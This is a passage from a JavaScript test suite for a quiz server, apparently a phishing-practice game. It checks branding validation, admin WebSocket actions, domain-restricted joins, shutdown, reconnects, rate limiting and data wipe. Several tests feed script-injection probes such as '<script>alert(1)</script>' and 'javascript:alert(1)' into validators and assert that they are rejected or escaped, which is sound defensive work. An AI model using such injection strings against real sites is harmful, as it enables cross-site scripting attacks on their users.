    try { validateBranding({ answerLockMode: 'instant' }); } catch { lockThrew = true; }
    ok(lockThrew, 'invalid answerLockMode rejected in strict mode');

    // eliminatedCanAnswer
    const elimDefault = validateBranding({});
    ok(elimDefault.eliminatedCanAnswer === false, 'eliminatedCanAnswer defaults to false');
    const elimOn = validateBranding({ eliminatedCanAnswer: true });
    ok(elimOn.eliminatedCanAnswer === true, 'eliminatedCanAnswer accepts true');
    const elimCoerced = validateBranding({ eliminatedCanAnswer: 1 });
    ok(elimCoerced.eliminatedCanAnswer === true, 'eliminatedCanAnswer coerces truthy');

    // lifelineRefill schedule
    const refillDefault = validateBranding({});
    ok(refillDefault.lifelineRefill === 'never', 'lifelineRefill defaults to "never"');
    const refillEach = validateBranding({ lifelineRefill: 'each-question' });
    ok(refillEach.lifelineRefill === 'each-question', 'lifelineRefill accepts "each-question"');
    const refillBonus = validateBranding({ lifelineRefill: 'at-bonus' });
    ok(refillBonus.lifelineRefill === 'at-bonus', 'lifelineRefill accepts "at-bonus"');
    let refillThrew = false;
    try { validateBranding({ lifelineRefill: 'always' }); } catch { refillThrew = true; }
    ok(refillThrew, 'invalid lifelineRefill rejected in strict mode');
    // Tolerant mode keeps the default rather than throwing.
    const refillTolerant = validateBranding({ lifelineRefill: 'always' }, { tolerant: true });
    ok(refillTolerant.lifelineRefill === 'never', 'lifelineRefill bad value falls back in tolerant mode');

    let threw = false;
    try { validateBranding({ companyDomain: 'no spaces allowed in here' }); } catch { threw = true; }
    ok(threw, 'invalid domain throws in strict mode');

    threw = false;
    try { validateBranding({ logoDataUri: 'javascript:alert(1)' }); } catch { threw = true; }
    ok(threw, 'non-data-URI logo throws');

    threw = false;
    try { validateBranding({ logoDataUri: 'data:image/gif;base64,AAAA' }); } catch { threw = true; }
    ok(threw, 'GIF logo rejected (not in allowlist)');

    threw = false;
    const bigLogo = 'data:image/png;base64,' + 'A'.repeat(300 * 1024);
    try { validateBranding({ logoDataUri: bigLogo }); } catch { threw = true; }
    ok(threw, 'oversized logo rejected');

    const out2 = validateBranding({ companyName: '<script>alert(1)</script>' });
    ok(out2.companyName === '&lt;script&gt;alert(1)&lt;/script&gt;', 'companyName sanitised');
  }

  section('Branding: answerLockMode persists via WS + appears in /branding.json');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { answerLockMode: 'confirm' } }
    }));
    const saved = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error');
    ok(saved.type === 'branding:saved' && saved.branding.answerLockMode === 'confirm', 'answerLockMode=confirm saved');
    const r = await request('GET', '/branding.json');
    const j = JSON.parse(r.body);
    ok(j.answerLockMode === 'confirm', '/branding.json exposes answerLockMode=confirm');

    // Bad value rejected over WS
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { answerLockMode: 'maybe' } }
    }));
    const rejected = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error');
    ok(rejected.type === 'error' && /answerLockMode/i.test(rejected.error || ''), 'invalid answerLockMode rejected');

    // Reset to quick to keep later tests deterministic.
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { answerLockMode: 'quick' } }
    }));
    await waitMessage(ws, m => m.type === 'branding:saved');
    try { ws.close(); } catch {}
  }

  section('Branding: showNamesAtEnd persists via WS + appears in /branding.json');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { showNamesAtEnd: false } }
    }));
    const saved = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error');
    ok(saved.type === 'branding:saved' && saved.branding.showNamesAtEnd === false, 'showNamesAtEnd=false saved');
    const r = await request('GET', '/branding.json');
    const j = JSON.parse(r.body);
    ok(j.showNamesAtEnd === false, '/branding.json exposes showNamesAtEnd=false');

    // Set back to true
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { showNamesAtEnd: true } }
    }));
    const saved2 = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error');
    ok(saved2.type === 'branding:saved' && saved2.branding.showNamesAtEnd === true, 'showNamesAtEnd=true round-trips');
    try { ws.close(); } catch {}
  }

  section('Branding: GET /branding.json is public');
  {
    const r = await request('GET', '/branding.json');
    ok(r.status === 200, '/branding.json → 200 anonymous');
    const j = JSON.parse(r.body);
    ok(typeof j.companyName === 'string', 'returns companyName field');
    ok(typeof j.companyDomain === 'string', 'returns companyDomain field');
    ok(j.logoDataUri === '', 'defaults: logoDataUri empty');
  }

  section('Branding: admin can update via WS, non-admin cannot');
  {
    // non-admin: host cookie attempts branding:update → silently ignored
    const host = await loginAs('host', process.env.HOST_TOKEN);
    const ws1 = await openWs({ cookie: host.cookie });
    ws1.send(JSON.stringify({ type: 'host:hello' }));
    await waitMessage(ws1, m => m.type === 'host:state');
    ws1.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { companyName: 'HOST_TRIED' } } }));
    await new Promise(r => setTimeout(r, 200));
    const r1 = await request('GET', '/branding.json');
    const j1 = JSON.parse(r1.body);
    ok(j1.companyName !== 'HOST_TRIED', 'host cookie cannot mutate branding (server ignored admin:action)');
    try { ws1.close(); } catch {}

    // admin: branding:update succeeds
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws2 = await openWs({ cookie: admin.cookie });
    ws2.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws2, m => m.type === 'admin:init');
    ws2.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { companyName: 'Acme Co', companyDomain: 'acme.example.com', restrictDomain: true, tagline: 'Phishing Practice', logoDataUri: '' } }
    }));
    const saved = await waitMessage(ws2, m => m.type === 'branding:saved' || m.type === 'error', 2000);
    ok(saved.type === 'branding:saved', 'admin gets branding:saved (no error: ' + (saved.error || '') + ')');

    // /branding.json now reflects the change
    const r2 = await request('GET', '/branding.json');
    const j2 = JSON.parse(r2.body);
    ok(j2.companyName === 'Acme Co', 'companyName updated');
    ok(j2.companyDomain === 'acme.example.com', 'companyDomain updated');
    ok(j2.restrictDomain === true, 'restrictDomain updated');

    try { ws2.close(); } catch {}
  }

  section('Branding: invalid payload returns an error to admin');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { companyDomain: 'not a domain' } }
    }));
    const msg = await waitMessage(ws, m => m.type === 'error' || m.type === 'branding:saved', 2000);
    ok(msg.type === 'error' && /domain/i.test(msg.error || ''), 'invalid domain produces an error message');
    try { ws.close(); } catch {}
  }

  section('Branding: restrictDomain blocks out-of-domain join');
  {
    // Branding is now {restrictDomain:true, companyDomain:'acme.example.com'}
    const ws = await openWs();
    // Wait for player:state push? We only need the joinCode — but it isn't broadcast to anonymous clients.
    // Instead, fetch the host snapshot via a host cookie.
    const host = await loginAs('host', process.env.HOST_TOKEN);
    const ws2 = await openWs({ cookie: host.cookie });
    ws2.send(JSON.stringify({ type: 'host:hello' }));
    const st = await waitMessage(ws2, m => m.type === 'host:state');
    const joinCode = st.state.joinCode;
    try { ws2.close(); } catch {}

    // Attempt join with wrong-domain email
    ws.send(JSON.stringify({ type: 'player:join', name: 'Mallory', email: 'mallory@evil.example', joinCode }));
    const reject = await waitMessage(ws, m => m.type === 'error' || m.type === 'player:joined', 2000);
    ok(reject.type === 'error' && /acme\.example\.com/.test(reject.error || ''), 'wrong-domain join rejected with helpful message');

    // Correct-domain email succeeds
    ws.send(JSON.stringify({ type: 'player:join', name: 'Alex', email: 'alex@acme.example.com', joinCode }));
    const accept = await waitMessage(ws, m => m.type === 'player:joined' || m.type === 'error', 2000);
    ok(accept.type === 'player:joined', 'correct-domain join accepted');
    try { ws.close(); } catch {}
  }

  section('Branding: config.json persists to disk');
  {
    ok(fs.existsSync(CONFIG_PATH), 'config.json exists on disk: ' + CONFIG_PATH);
    const onDisk = JSON.parse(fs.readFileSync(CONFIG_PATH, 'utf8'));
    ok(onDisk.companyName === 'Acme Co', 'disk file has updated companyName');
    // Reload from disk (simulating a fresh boot)
    const loaded = loadBranding();
    ok(loaded.companyName === 'Acme Co' && loaded.companyDomain === 'acme.example.com', 'loadBranding() reads the saved values');
  }

  section('Branding: restore unrestricted joins for downstream tests');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { restrictDomain: false, companyDomain: '' } }
    }));
    const saved = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error', 2000);
    ok(saved.type === 'branding:saved' && saved.branding.restrictDomain === false, 'domain restriction disabled again');
    try { ws.close(); } catch {}
  }

  section('Graceful shutdown: SIGTERM broadcasts server:shutdown to clients');
  {
    // Spin up an anonymous player WS so we can verify it receives the
    // "reconnect" notice when gracefulShutdown() fires. We pass exit:false so
    // the handler doesn't actually kill the test runner.
    const p = await openWs();
    // Send something so the server treats this socket as live; the response
    // doesn't matter for this test.
    p.send(JSON.stringify({ type: 'player:hello' }));
    // Wait a tick to ensure the WS connection is registered server-side.
    await new Promise(r => setTimeout(r, 100));

    let shutdownMsg = null;
    p.on('message', raw => {
      try {
        const m = JSON.parse(raw);
        if (m.type === 'server:shutdown') shutdownMsg = m;
      } catch {}
    });

    // Fire the handler in test mode.
    const handle = gracefulShutdown('SIGTEST', { exit: false });
    ok(handle && typeof handle.reset === 'function', 'gracefulShutdown returns a reset handle in test mode');

    // Re-entry should be a no-op (returns null).
    const second = gracefulShutdown('SIGTEST', { exit: false });
    ok(second === null, 're-entry while latched returns null (idempotent)');

    // Give the WS broadcast a beat to flush.
    await new Promise(r => setTimeout(r, 150));
    ok(shutdownMsg !== null, 'connected WS client received a server:shutdown message');
    ok(shutdownMsg && /restart/i.test(shutdownMsg.message || ''), 'shutdown message text is informative');

    // Reset latch so the test harness can keep running (and so any later
    // require()'rs aren't stuck in shutdown state).
    handle.reset();
    try { p.close(); } catch {}
  }

  section('Graceful shutdown: final=true sets the flag on the broadcast');
  {
    // Same setup as above but with the `final` flag — clients use this to
    // pin a terminal banner and stop their reconnect loop.
    const p = await openWs();
    p.send(JSON.stringify({ type: 'player:hello' }));
    await new Promise(r => setTimeout(r, 100));
    let msg = null;
    p.on('message', raw => {
      try { const m = JSON.parse(raw); if (m.type === 'server:shutdown') msg = m; } catch {}
    });
    const handle = gracefulShutdown('ADMIN_TEST', { exit: false, final: true, reason: 'Session ended via test' });
    await new Promise(r => setTimeout(r, 150));
    ok(msg && msg.final === true, 'broadcast carries final=true');
    ok(msg && msg.message === 'Session ended via test', 'broadcast surfaces the custom reason');
    if (handle) handle.reset();
    try { p.close(); } catch {}
  }

  section('Branding: sessionClosed + closedSessionCta validation');
  {
    const def = validateBranding({});
    ok(def.sessionClosed === false, 'sessionClosed defaults to false');
    ok(def.closedSessionCtaLabel === '', 'CTA label default empty');
    ok(def.closedSessionCtaUrl === '', 'CTA url default empty');
    const on = validateBranding({ sessionClosed: true, closedSessionCtaLabel: 'Take the survey', closedSessionCtaUrl: 'https://survey.example.com/x' });
    ok(on.sessionClosed === true, 'sessionClosed accepts true');
    ok(on.closedSessionCtaLabel === 'Take the survey', 'CTA label persisted');
    ok(on.closedSessionCtaUrl === 'https://survey.example.com/x', 'https CTA URL accepted');
    const mailto = validateBranding({ closedSessionCtaUrl: 'mailto:facilitator@example.com' });
    ok(mailto.closedSessionCtaUrl === 'mailto:facilitator@example.com', 'mailto: CTA URL accepted');
    let threw = false;
    try { validateBranding({ closedSessionCtaUrl: 'javascript:alert(1)' }); } catch { threw = true; }
    ok(threw, 'javascript: CTA URL rejected in strict mode');
    threw = false;
    try { validateBranding({ closedSessionCtaUrl: 'https://x.example/<script>' }); } catch { threw = true; }
    ok(threw, 'CTA URL with control chars rejected');
    // Tolerant mode drops invalid value rather than throwing.
    const tol = validateBranding({ closedSessionCtaUrl: 'ftp://nope' }, { tolerant: true });
    ok(tol.closedSessionCtaUrl === '', 'tolerant mode drops invalid CTA URL');
  }

  section('Session control: close blocks new player joins; reopen restores them');
  {
    // Persistent listener pattern — admin:hello fires admin:init + admin:state
    // synchronously, so a one-shot waitMessage on admin:state races.
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const aws = await openWs({ cookie: a.cookie });
    const adminLatest = { state: null };
    aws.on('message', raw => {
      try {
        const m = JSON.parse(raw);
        if (m.type === 'admin:state') adminLatest.state = m.state;
      } catch {}
    });
    aws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(aws, m => m.type === 'admin:init', 2000);
    // Tiny pause for the synchronous admin:state push to land.
    await new Promise(r => setTimeout(r, 100));
    const joinCode = adminLatest.state && adminLatest.state.joinCode;
    ok(typeof joinCode === 'string' && joinCode.length >= 4, 'admin:state delivered a join code');

    // Close session.
    aws.send(JSON.stringify({ type: 'admin:action', action: 'session:close' }));
    const closed = await waitMessage(aws, m => m.type === 'branding:saved' || m.type === 'error', 2000);
    ok(closed.type === 'branding:saved' && closed.branding.sessionClosed === true, 'session:close saved sessionClosed=true');

    // Player attempts to join — should be rejected.
    const p = await openWs();
    p.send(JSON.stringify({ type: 'player:join', name: 'Late Larry', email: 'late@test.example', joinCode }));
    const err = await waitMessage(p, m => m.type === 'error' || m.type === 'player:joined', 2000);
    ok(err.type === 'error' && /session has ended/i.test(err.error || ''), 'new join rejected with "session has ended"');
    try { p.close(); } catch {}

    // Reopen.
    aws.send(JSON.stringify({ type: 'admin:action', action: 'session:reopen' }));
    const reopened = await waitMessage(aws, m => m.type === 'branding:saved' || m.type === 'error', 2000);
    ok(reopened.type === 'branding:saved' && reopened.branding.sessionClosed === false, 'session:reopen saved sessionClosed=false');

    // Same join now succeeds.
    const p2 = await openWs();
    p2.send(JSON.stringify({ type: 'player:join', name: 'Tim Two', email: 'tim2@test.example', joinCode }));
    const ok2 = await waitMessage(p2, m => m.type === 'error' || m.type === 'player:joined', 2000);
    ok(ok2.type === 'player:joined', 'join succeeds after reopen');
    try { p2.close(); aws.close(); } catch {}
  }
}

// ----------------------------------------------------------------------------
// Consent text — APP 5 / Privacy Act notice on the player join screen.
// ----------------------------------------------------------------------------
async function consentTextTests() {
  section('Consent text (S1): default + admin override + sanitisation');

  // 1. Default branding exposes the DEFAULT_CONSENT_TEXT via /branding.json.
  // The test harness may have mutated branding via earlier tests, so we set
  // a known value and verify the round-trip rather than asserting defaults.
  {
    const v = validateBranding({ consentText: DEFAULT_CONSENT_TEXT }, { tolerant: false });
    ok(typeof v.consentText === 'string' && v.consentText.length > 0, 'validateBranding accepts a default consent string');
  }

  // 2. Admin saves a custom consent string — round-trips via /branding.json.
  {
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: a.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    const customText = 'Custom notice — data lives only in memory <em>during this session</em>.';
    ws.send(JSON.stringify({
      type: 'admin:action',
      action: 'branding:update',
      payload: { branding: { consentText: customText, theme: { ...DEFAULT_THEME } } }
    }));
    await waitMessage(ws, m => m.type === 'branding:saved');
    try { ws.close(); } catch {}
    const r = await request('GET', '/branding.json');
    const j = JSON.parse(r.body);
    ok(typeof j.consentText === 'string' && j.consentText.includes('Custom notice'), 'admin-set consent text round-trips through /branding.json');
    ok(j.consentText.includes('<em>'), 'allowlist tags survive sanitisation');
    ok(!/onerror=/i.test(j.consentText), 'no on* attributes leak through sanitiser');
  }

  // 3. Script-injection payload is escaped.
  {
    const v = validateBranding({ consentText: '<script>alert(1)</script><em>safe</em>' }, { tolerant: false });
    ok(!v.consentText.includes('<script>'), 'raw <script> stripped');
    ok(v.consentText.includes('<em>safe</em>'), '<em> from allowlist kept');
  }

  // 4. Empty string is honoured (operator opts out of any notice).
  {
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: a.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { consentText: '', theme: { ...DEFAULT_THEME } } }
    }));
    await waitMessage(ws, m => m.type === 'branding:saved');
    try { ws.close(); } catch {}
    const r = await request('GET', '/branding.json');
    const j = JSON.parse(r.body);
    ok(j.consentText === '', 'empty consentText is preserved (opt-out)');
  }

  // 5. Restore a sensible default so downstream tests aren't surprised.
  {
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: a.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { consentText: DEFAULT_CONSENT_TEXT, theme: { ...DEFAULT_THEME } } }
    }));
    await waitMessage(ws, m => m.type === 'branding:saved');
    try { ws.close(); } catch {}
  }

  // 6. The player HTML carries a renderable #consentText element. We assert
  // structure, not text — the text is populated client-side from /branding.json.
  {
    const r = await request('GET', '/');
    ok(r.status === 200, 'GET / returns 200');
    ok(/id="consentText"/.test(r.body), 'player HTML has a #consentText element');
  }
}

// ----------------------------------------------------------------------------
// Player reconnect window.
// ----------------------------------------------------------------------------
async function playerReconnectTests() {
  section('Player reconnect: sleeping phone can reattach during an active game');

  const a = await loginAs('admin', process.env.ADMIN_TOKEN);
  const ws = await openWs({ cookie: a.cookie });
  const adminLatest = { state: null };
  ws.on('message', raw => {
    try {
      const m = JSON.parse(raw);
      if (m.type === 'admin:state') adminLatest.state = m.state;
    } catch {}
  });
  ws.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(ws, m => m.type === 'admin:init');

  function fireHost(action, payload) {
    ws.send(JSON.stringify({
      type: 'admin:action',
      action: 'game:host-action',
      payload: { hostAction: action, hostPayload: payload || {} }
    }));
  }
  async function awaitState(pred, timeout = 4000) {
    const start = Date.now();
    while (Date.now() - start < timeout) {
      if (adminLatest.state && pred(adminLatest.state)) return adminLatest.state;
      await new Promise(r => setTimeout(r, 30));
    }
    throw new Error('awaitState timed out; last phase=' + (adminLatest.state && adminLatest.state.phase));
  }

  await awaitState(s => !!s, 2000).catch(() => null);
  const beforeJoinCode = adminLatest.state && adminLatest.state.joinCode;
  fireHost('reset-game');
  await awaitState(s => s.phase === 'lobby' && (!beforeJoinCode || s.joinCode !== beforeJoinCode));
  ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
  await waitMessage(ws, m => m.type === 'admin:questions', 3000);
  const lobby = await awaitState(s => s.phase === 'lobby' && s.totalQuestions === 10);
  ok(lobby.reconnectWindowMs === 300000, 'admin state exposes 5-minute reconnect window');

  const joinCode = lobby.joinCode;
  const p1 = await openWs();
  p1.send(JSON.stringify({ type: 'player:join', name: 'Sleepy User', email: 'sleepy@test.example', joinCode }));
  const joined = await waitMessage(p1, m => m.type === 'player:joined' || m.type === 'error', 2000);
  ok(joined.type === 'player:joined', 'player joins before game start');
  const playerId = joined.playerId;
  await awaitState(s => s.playerCount === 1 && s.players[0].id === playerId);

  ws.send(JSON.stringify({
    type: 'admin:action',
    action: 'player:set-score',
    payload: { playerId, score: 7 }
  }));
  const scored = await awaitState(s => s.players.some(p => p.id === playerId && p.score === 7));
  ok(scored.players.find(p => p.id === playerId).score === 7, 'baseline score set before disconnect');

  fireHost('start-game');
  await awaitState(s => s.phase === 'question');

  p1.close();
  const disconnected = await awaitState(s => {
    const p = s.players.find(x => x.id === playerId);
    return p && !p.online && p.disconnectedAt;
  });
  const discPlayer = disconnected.players.find(p => p.id === playerId);
  ok(discPlayer.reconnectExpiresAt === discPlayer.disconnectedAt + disconnected.reconnectWindowMs, 'admin state exposes reconnect expiry timestamp');

  const p2 = await openWs();
  p2.send(JSON.stringify({
    type: 'player:join',
    name: 'Sleepy User',
    email: 'sleepy@test.example',
    joinCode,
    reconnectId: playerId
  }));
  const rejoined = await waitMessage(p2, m => m.type === 'player:joined' || m.type === 'error', 2000);
  ok(rejoined.type === 'player:joined' && rejoined.playerId === playerId, 'reconnect returns the same playerId during active game');

  const after = await awaitState(s => {
    const p = s.players.find(x => x.id === playerId);
    return s.playerCount === 1 && p && p.online && p.score === 7 && s.phase === 'question';
  });
  const afterPlayer = after.players.find(p => p.id === playerId);
  ok(after.playerCount === 1, 'reconnect does not create a duplicate roster row');
  ok(afterPlayer.online === true, 'player is online again after reconnect');
  ok(afterPlayer.score === 7, 'player score is preserved after reconnect');

  try { ws.close(); p2.close(); } catch {}
}

// ----------------------------------------------------------------------------
// WebSocket player:join rate limiter (S2).
// ----------------------------------------------------------------------------
async function joinRateLimitTests() {
  section('player:join rate limit (S2): wrong-code brute-force is throttled');

  // Drive recordJoinFailure synchronously — same code path as the WS handler.
  // Avoid touching the live socket so we don't interact with other tests.
  const ip = '203.0.113.42';   // RFC 5737 test net
  clearJoinFailures(ip);
  ok(!isJoinBlocked(ip), 'fresh IP starts unblocked');

  for (let i = 0; i < JOIN_FAILURE_MAX - 1; i++) recordJoinFailure(ip);
  ok(!isJoinBlocked(ip), `${JOIN_FAILURE_MAX - 1} failures still below threshold`);

  recordJoinFailure(ip);
  ok(isJoinBlocked(ip), `${JOIN_FAILURE_MAX} failures triggers block`);

  // Different IP still works.
  const other = '203.0.113.99';
  clearJoinFailures(other);
  ok(!isJoinBlocked(other), 'block is per-IP, not global');

  // clearJoinFailures unblocks.
  clearJoinFailures(ip);
  ok(!isJoinBlocked(ip), 'clearJoinFailures unblocks the IP');

  // End-to-end: a WS join with the wrong code increments the per-IP counter.
  // 127.0.0.1 is the only IP we can drive from here, so we clear before and
  // after to avoid bleed into other tests.
  clearJoinFailures('127.0.0.1');
  const ws = await openWs();
  ws.send(JSON.stringify({ type: 'player:join', name: 'X', email: 'x@x.test', joinCode: '0000' }));
  await waitMessage(ws, m => m.type === 'error' && /wrong join code/i.test(m.error || ''));
  ok(true, 'live WS reports wrong join code as an error message');
  try { ws.close(); } catch {}
  // Note: 127.0.0.1 may or may not be tracked depending on header parsing —
  // we don't assert isJoinBlocked here so other tests still join freely.
  clearJoinFailures('127.0.0.1');
}

// ----------------------------------------------------------------------------
// /health (O2): readiness for PaaS health checks.
// ----------------------------------------------------------------------------
async function healthEndpointTests() {
  section('/health (O2): readiness signal');
  const r = await request('GET', '/health');
  ok(r.status === 200, 'GET /health returns 200 when up');
  let j;
  try { j = JSON.parse(r.body); } catch { j = null; }
  ok(j && j.ok === true, 'body parses as JSON with ok:true');
  ok(j && Object.keys(j).join(',') === 'ok', 'public /health reveals nothing but ok (no phase, player count or uptime)');
  ok(r.headers['cache-control'] && /no-store/.test(r.headers['cache-control']), 'response sets cache-control: no-store');
  const adminH = await loginAs('admin', process.env.ADMIN_TOKEN);
  const rd = await request('GET', '/health', { headers: { cookie: adminH.cookie } });
  let jd; try { jd = JSON.parse(rd.body); } catch { jd = null; }
  ok(jd && jd.ok === true && typeof jd.uptimeSec === 'number' && jd.uptimeSec >= 0, 'signed-in admin: uptimeSec is a non-negative number');
  ok(jd && typeof jd.questionsLoaded === 'number', 'signed-in admin: questionsLoaded is exposed (may be 0 in a fresh deploy)');
  ok(jd && (jd.phase === 'lobby' || jd.phase === 'question' || jd.phase === 'reveal' || jd.phase === 'end'), 'signed-in admin: phase is a known game phase');
}

// ----------------------------------------------------------------------------
// Export & Wipe (O3): /admin/data:wipe end-to-end semantics.
// ----------------------------------------------------------------------------
async function dataWipeTests() {
  section('Data wipe (O3): export + delete in lobby is allowed; mid-game refused');

  // Reset to lobby state first.
  {
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: a.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'reset-game' } }));
    await new Promise(r => setTimeout(r, 80));
    try { ws.close(); } catch {}
  }

  // 1. Unauthenticated POST → 401/redirect (not allowed).
  {
    const r = await request('POST', '/admin/data:wipe', {
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'confirm=WIPE+DATA'
    });
    ok(r.status === 401 || r.status === 302, 'unauthenticated wipe is rejected');
  }

  // 2. Authenticated but wrong confirmation string → 400.
  {
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const r = await request('POST', '/admin/data:wipe', {
      headers: { 'Content-Type': 'application/x-www-form-urlencoded', cookie: a.cookie },
      body: 'confirm=wipe+data'   // lowercase, doesn't match
    });
    ok(r.status === 400, 'wrong confirmation string is rejected with 400');
    ok(/wipe data/i.test(r.body), 'error message mentions the expected literal');
  }

  // 3. Authenticated and confirmed → 200 with xlsx body + files deleted + media index cleared.
  {
    // Seed a config file, a question image, and a stale tmp file so we can assert wipe cleans all of them.
    const fs = require('fs');
    fs.writeFileSync(CONFIG_PATH, JSON.stringify({ companyName: 'WipeTest', theme: { ...DEFAULT_THEME } }), 'utf8');
    const beforeCfg = fs.existsSync(CONFIG_PATH);
    ok(beforeCfg, 'pre-wipe: config.json exists on disk');

    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const h = await loginAs('host', process.env.HOST_TOKEN);
    const aws = await openWs({ cookie: a.cookie });
    const hws = await openWs({ cookie: h.cookie });
    aws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(aws, m => m.type === 'admin:init');
    hws.send(JSON.stringify({ type: 'host:hello' }));
    await waitMessage(hws, m => m.type === 'host:state');

    const wipePng = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
    aws.send(JSON.stringify({
      type: 'admin:action',
      action: 'questions:update',
      payload: { main: [{ q: 'Wipe media check', options: ['A', 'B', 'C', 'D'], correct: 0, lesson: 'L', image: wipePng }], bonus: [] }
    }));
    await waitMessage(aws, m => m.type === 'admin:questions');
    aws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'start-game', force: true } }));
    const hostQ = await waitMessage(hws, m => m.type === 'host:state' && m.state.phase === 'question');
    const wipeMediaUrl = hostQ.state.currentQuestion && hostQ.state.currentQuestion.image;
    aws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'return-to-lobby' } }));
    await waitMessage(aws, m => m.type === 'admin:state' && m.state.phase === 'lobby');
    try { hws.close(); aws.close(); } catch {}

    const preMedia = await request('GET', wipeMediaUrl);
    ok(preMedia.status === 200, 'pre-wipe: /media/q/:hash serves uploaded question image');
    const staleTmp = QUESTIONS_PATH + '.' + process.pid + '.tmp';
    fs.writeFileSync(staleTmp, 'stale-tmp', 'utf8');

    const r = await request('POST', '/admin/data:wipe', {
      headers: { 'Content-Type': 'application/x-www-form-urlencoded', cookie: a.cookie },
      body: 'confirm=WIPE+DATA'
    });
    ok(r.status === 200, 'valid wipe returns 200');
    ok(/openxmlformats/.test(String(r.headers['content-type'] || '')), 'response content-type is xlsx');
    ok(r.buffer && r.buffer.slice(0, 2).toString() === 'PK', 'body is a ZIP (xlsx) magic header');

    // Files removed (config.json, questions.json, stale tmp) and old /media/q/:hash returns 404.
    ok(!fs.existsSync(CONFIG_PATH), 'config.json removed by wipe');
    ok(!fs.existsSync(staleTmp), 'stale questions.json.<pid>.tmp removed by wipe');
    const postMedia = await request('GET', wipeMediaUrl);
    ok(postMedia.status === 404, 'post-wipe: old /media/q/:hash returns 404');
  }
}

// ----------------------------------------------------------------------------
// v1.1.1 security-audit regression tests (F1, F2, F4, F5, F6, F7).
// Each section maps to a finding in the 2026-05-19 Railway-targeted review.
// ----------------------------------------------------------------------------
// ----------------------------------------------------------------------------
// A11Y: the served markup keeps the accessibility fixes (static checks)
// ----------------------------------------------------------------------------
// WCAG 2.x relative-luminance contrast ratio between two #rrggbb colours.
function contrastRatio(hexA, hexB) {
  const lum = hex => {
    const [r, g, b] = [1, 3, 5].map(i => parseInt(hex.slice(i, i + 2), 16) / 255)
      .map(c => (c <= 0.03928 ? c / 12.92 : Math.pow((c + 0.055) / 1.055, 2.4)));
    return 0.2126 * r + 0.7152 * g + 0.0722 * b;
  };
  const [hi, lo] = [lum(hexA), lum(hexB)].sort((a, b) => b - a);
  return (hi + 0.05) / (lo + 0.05);
}

async function a11yMarkupTests() {
  section('A11Y: player page — zoom, join form, answer-state semantics, contrast');
  {
    const r = await request('GET', '/');
    const body = r.body;
    ok(r.status === 200, 'GET / (player page) returns 200');
    ok(!/user-scalable\s*=\s*no/i.test(body), 'viewport meta allows pinch-zoom (no user-scalable=no) — WCAG 1.4.4');
    ok(/<form class="join-card" id="joinForm" novalidate>/.test(body), 'join fields live inside <form id="joinForm"> so Enter / Go submits');
    const inputs = ['joinCodeInput', 'nameInput', 'emailInput'];
